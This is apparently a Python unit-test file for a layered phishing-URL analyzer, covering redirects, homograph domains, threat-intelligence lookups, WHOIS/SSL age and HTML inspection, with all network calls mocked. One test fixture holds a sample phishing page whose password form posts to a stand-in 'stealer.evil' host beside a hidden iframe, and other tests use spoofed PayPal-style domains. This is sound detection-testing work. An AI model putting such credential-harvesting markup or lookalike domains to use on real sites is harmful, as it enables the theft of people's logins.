import socket
import ssl
import unittest
from datetime import datetime, timedelta, timezone
from unittest.mock import MagicMock, patch

import requests

from analyzer import PhishingAnalyzer


def make_mock_response(
    url="https://example.com",
    status_code=200,
    history=None,
    headers=None,
    text="",
    json_data=None,
):
    resp = MagicMock()
    resp.url = url
    resp.status_code = status_code
    resp.history = history or []
    resp.headers = headers or {"Content-Type": "text/html; charset=utf-8"}
    resp.text = text
    resp.json.return_value = json_data or {}
    resp.close = MagicMock()
    return resp


class TestPhishingAnalyzerEdgeCases(unittest.TestCase):
    def setUp(self):
        self.analyzer = PhishingAnalyzer()
        self.analyzer.vt_key = "fake_vt_key"
        self.analyzer.gsb_key = "fake_gsb_key"

    # --- Layer 1: Input Normalization, Redirects & Punycode ---

    def test_layer1_excessive_redirects(self):
        hops = [make_mock_response(url=f"http://hop{i}.example") for i in range(3)]
        final = make_mock_response(url="https://final.example", history=hops)
        with patch("analyzer.requests.get", return_value=final):
            final_url, redirects, score, notes = self.analyzer._layer1_unfurl("http://start.example")
        self.assertEqual(final_url, "https://final.example")
        self.assertEqual(len(redirects), 3)
        self.assertEqual(score, 15)
        self.assertTrue(any("Excessive redirects" in n for n in notes))

    def test_layer1_single_redirect_no_penalty(self):
        hops = [make_mock_response(url="http://short.example")]
        final = make_mock_response(url="https://dest.example", history=hops)
        with patch("analyzer.requests.get", return_value=final):
            _, redirects, score, notes = self.analyzer._layer1_unfurl("http://short.example")
        self.assertEqual(len(redirects), 1)
        self.assertEqual(score, 0)
        self.assertTrue(any("Redirected 1 time(s)" in n for n in notes))

    def test_layer1_punycode_homograph_detection(self):
        # Cyrillic 'а' inside 'paypаl.com'
        homograph = "https://payp\u0430l.com"
        final = make_mock_response(url=homograph)
        with patch("analyzer.requests.get", return_value=final):
            _, _, score, notes = self.analyzer._layer1_unfurl(homograph)
        self.assertGreaterEqual(score, 35)
        self.assertTrue(any("Homograph/Punycode" in n for n in notes))

    def test_layer1_network_timeout_handled(self):
        with patch("analyzer.requests.get", side_effect=requests.Timeout("timed out")):
            final_url, redirects, score, notes = self.analyzer._layer1_unfurl("http://slow.example")
        self.assertEqual(final_url, "http://slow.example")
        self.assertEqual(redirects, [])
        self.assertEqual(score, 0)
        self.assertTrue(any("Timeout" in n for n in notes))

    # --- Layer 2: Threat Intelligence APIs ---

    def test_layer2_virustotal_malicious_and_cap(self):
        vt_resp = make_mock_response(
            status_code=200,
            json_data={"data": {"attributes": {"last_analysis_stats": {"malicious": 10, "suspicious": 0}}}},
        )
        gsb_resp = make_mock_response(status_code=200, json_data={})
        with patch("analyzer.requests.get", side_effect=[vt_resp, gsb_resp]):
            score, notes = self.analyzer._layer2_threat_intel("http://evil.example")
        self.assertEqual(score, 80)  # min(80, 40 + 10*10)
        self.assertTrue(any("malicious (10 engines)" in n for n in notes))

    def test_layer2_virustotal_suspicious_only(self):
        vt_resp = make_mock_response(
            status_code=200,
            json_data={"data": {"attributes": {"last_analysis_stats": {"malicious": 0, "suspicious": 2}}}},
        )
        gsb_resp = make_mock_response(status_code=200, json_data={})
        with patch("analyzer.requests.get", side_effect=[vt_resp, gsb_resp]):
            score, notes = self.analyzer._layer2_threat_intel("http://sketchy.example")
        self.assertEqual(score, 25)
        self.assertTrue(any("suspicious (2 engines)" in n for n in notes))

    def test_layer2_virustotal_404_and_rate_limit_429(self):
        vt_404 = make_mock_response(status_code=404)
        gsb_429 = make_mock_response(status_code=429)
        with patch("analyzer.requests.get", side_effect=[vt_404, gsb_429]):
            score, notes = self.analyzer._layer2_threat_intel("http://new.example")
        self.assertEqual(score, 0)
        self.assertTrue(any("not yet in database" in n for n in notes))
        self.assertTrue(any("HTTP 429" in n for n in notes))

    def test_layer2_gsb_flagged_threat(self):
        vt_clean = make_mock_response(
            status_code=200,
            json_data={"data": {"attributes": {"last_analysis_stats": {"malicious": 0, "suspicious": 0}}}},
        )
        gsb_hit = make_mock_response(
            status_code=200,
            json_data={"threats": [{"threatTypes": ["SOCIAL_ENGINEERING"]}]},
        )
        with patch("analyzer.requests.get", side_effect=[vt_clean, gsb_hit]):
            score, notes = self.analyzer._layer2_threat_intel("http://phish.example")
        self.assertEqual(score, 80)
        self.assertTrue(any("FLAGGED URL" in n for n in notes))

    def test_layer2_missing_api_keys_skipped(self):
        self.analyzer.vt_key = ""
        self.analyzer.gsb_key = ""
        score, notes = self.analyzer._layer2_threat_intel("http://example.com")
        self.assertEqual(score, 0)
        self.assertEqual(len(notes), 2)
        self.assertTrue(all("not configured" in n for n in notes))

    # --- Layer 3: Lexical, Brand Spoofing, IP, SSL & WHOIS ---

    def _run_layer3(self, url, whois_created=None, whois_err=None, ssl_not_before=None, ssl_err=None):
        from urllib.parse import urlparse
        import tldextract

        parsed = urlparse(url)
        ext = tldextract.extract(url)
        domain = f"{ext.domain}.{ext.suffix}" if ext.suffix else ext.domain
        hostname = parsed.hostname or ""

        whois_mock = MagicMock()
        if whois_err:
            whois_patch = patch("analyzer.whois.whois", side_effect=whois_err)
        else:
            whois_mock.creation_date = whois_created
            whois_patch = patch("analyzer.whois.whois", return_value=whois_mock)

        ssl_patch = patch("analyzer.socket.create_connection")
        with whois_patch, ssl_patch as mock_conn:
            if ssl_err:
                mock_conn.side_effect = ssl_err
            else:
                ssock = MagicMock()
                ssock.getpeercert.return_value = {"notBefore": ssl_not_before} if ssl_not_before else {}
                ctx_mock = MagicMock()
                ctx_mock.wrap_socket.return_value.__enter__.return_value = ssock
                mock_conn.return_value.__enter__.return_value = MagicMock()
                with patch("analyzer.ssl.create_default_context", return_value=ctx_mock):
                    return self.analyzer._layer3_deep_inspection(url, parsed, ext, domain, hostname)
            return self.analyzer._layer3_deep_inspection(url, parsed, ext, domain, hostname)

    def test_layer3_raw_ipv4_and_at_symbol_and_long_url(self):
        long_url = "http://user@192.168.1.50/" + ("a" * 60)
        score, notes = self._run_layer3(long_url, whois_err=Exception("no whois"))
        self.assertTrue(any("Unusually long URL" in n for n in notes))
        self.assertTrue(any("'@' symbol" in n for n in notes))
        self.assertTrue(any("raw IP address" in n for n in notes))
        self.assertTrue(any("not using HTTPS" in n for n in notes))
        self.assertGreaterEqual(score, 100)

    def test_layer3_suspicious_tld_and_deep_subdomains_and_brand_spoof(self):
        url = "https://paypal.login.verify.account-update.xyz/signin"
        old_date = datetime.now(timezone.utc) - timedelta(days=5)
        score, notes = self._run_layer3(url, whois_created=old_date)
        self.assertTrue(any("top-level domain (.xyz)" in n for n in notes))
        self.assertTrue(any("Deeply nested subdomains" in n for n in notes))
        self.assertTrue(any("brand spoofing: 'paypal'" in n for n in notes))
        self.assertTrue(any("newly registered" in n for n in notes))
        self.assertGreaterEqual(score, 100)

    def test_layer3_whois_list_creation_date_and_naive_datetime(self):
        # Some registrars return a list of naive datetimes
        naive_old = (datetime.now() - timedelta(days=100))
        score, notes = self._run_layer3("https://young-site.com", whois_created=[naive_old, naive_old])
        self.assertTrue(any("relatively young" in n for n in notes))
        self.assertEqual(score, 15)

    def test_layer3_new_ssl_certificate_and_ssl_failure(self):
        recent = (datetime.now(timezone.utc) - timedelta(days=3)).strftime("%b %d %H:%M:%S %Y GMT")
        old_domain = datetime.now(timezone.utc) - timedelta(days=400)
        score_new, notes_new = self._run_layer3("https://valid-host.com", whois_created=old_domain, ssl_not_before=recent)
        self.assertEqual(score_new, 15)
        self.assertTrue(any("SSL certificate is very new" in n for n in notes_new))

        score_fail, notes_fail = self._run_layer3(
            "https://bad-ssl.com", whois_created=old_domain, ssl_err=ssl.SSLError("bad cert")
        )
        self.assertEqual(score_fail, 25)
        self.assertTrue(any("SSL/TLS certificate verification failed" in n for n in notes_fail))

    # --- Layer 4: HTML Content, Forms, Hidden Iframes & Urgency ---

    def test_layer4_external_form_password_iframe_and_urgency(self):
        html = """
        <html><body>
            <p>URGENT ACTION! Your account suspended in 24 hours.</p>
            <form action="https://stealer.evil/collect">
                <input type="password" name="pw" />
            </form>
            <iframe style="display: none;" src="https://tracker.evil"></iframe>
        </body></html>
        """
        resp = make_mock_response(text=html)
        with patch("analyzer.requests.get", return_value=resp):
            score, notes = self.analyzer._layer4_content_inspection("https://victim.example", "victim.example")
        self.assertEqual(score, 65)  # 30 (external form) + 20 (hidden iframe) + 15 (urgency)
        self.assertTrue(any("1 password input field" in n for n in notes))
        self.assertTrue(any("external domain: stealer.evil" in n for n in notes))
        self.assertTrue(any("Hidden iframe detected" in n for n in notes))
        self.assertTrue(any("Urgency keywords found" in n for n in notes))

    def test_layer4_non_html_skipped(self):
        resp = make_mock_response(headers={"Content-Type": "application/pdf"}, text="%PDF-1.4")
        with patch("analyzer.requests.get", return_value=resp):
            score, notes = self.analyzer._layer4_content_inspection("https://example.com/file.pdf", "example.com")
        self.assertEqual(score, 0)
        self.assertEqual(notes, [])

    def test_layer4_same_domain_form_not_flagged(self):
        html = '<form action="https://example.com/login"><input type="password" /></form>'
        resp = make_mock_response(text=html)
        with patch("analyzer.requests.get", return_value=resp):
            score, notes = self.analyzer._layer4_content_inspection("https://example.com", "example.com")
        self.assertEqual(score, 0)
        self.assertFalse(any("external domain" in n for n in notes))

    # --- Layer 5: End-to-End Verdict Thresholds & Score Clamping ---

    def test_end_to_end_verdicts_and_clamping(self):
        with (
            patch.object(self.analyzer, "_layer1_unfurl", return_value=("https://a.com", [], 0, [])),
            patch.object(self.analyzer, "_layer2_threat_intel", return_value=(0, [])),
            patch.object(self.analyzer, "_layer3_deep_inspection", return_value=(20, [])),
            patch.object(self.analyzer, "_layer4_content_inspection", return_value=(0, [])),
        ):
            r = self.analyzer.analyze("a.com")  # missing scheme edge case
            self.assertEqual(r["risk_score"], 20)
            self.assertIn("LOW RISK", r["verdict"])

        with (
            patch.object(self.analyzer, "_layer1_unfurl", return_value=("https://b.com", [], 15, [])),
            patch.object(self.analyzer, "_layer2_threat_intel", return_value=(0, [])),
            patch.object(self.analyzer, "_layer3_deep_inspection", return_value=(15, [])),
            patch.object(self.analyzer, "_layer4_content_inspection", return_value=(0, [])),
        ):
            r = self.analyzer.analyze("https://b.com")
            self.assertEqual(r["risk_score"], 30)
            self.assertIn("SUSPICIOUS", r["verdict"])

        with (
            patch.object(self.analyzer, "_layer1_unfurl", return_value=("https://c.com", [], 40, [])),
            patch.object(self.analyzer, "_layer2_threat_intel", return_value=(80, [])),
            patch.object(self.analyzer, "_layer3_deep_inspection", return_value=(30, [])),
            patch.object(self.analyzer, "_layer4_content_inspection", return_value=(20, [])),
        ):
            r = self.analyzer.analyze("https://c.com")
            self.assertEqual(r["risk_score"], 100)  # clamped at 100
            self.assertIn("HIGH RISK", r["verdict"])


if __name__ == "__main__":
    unittest.main()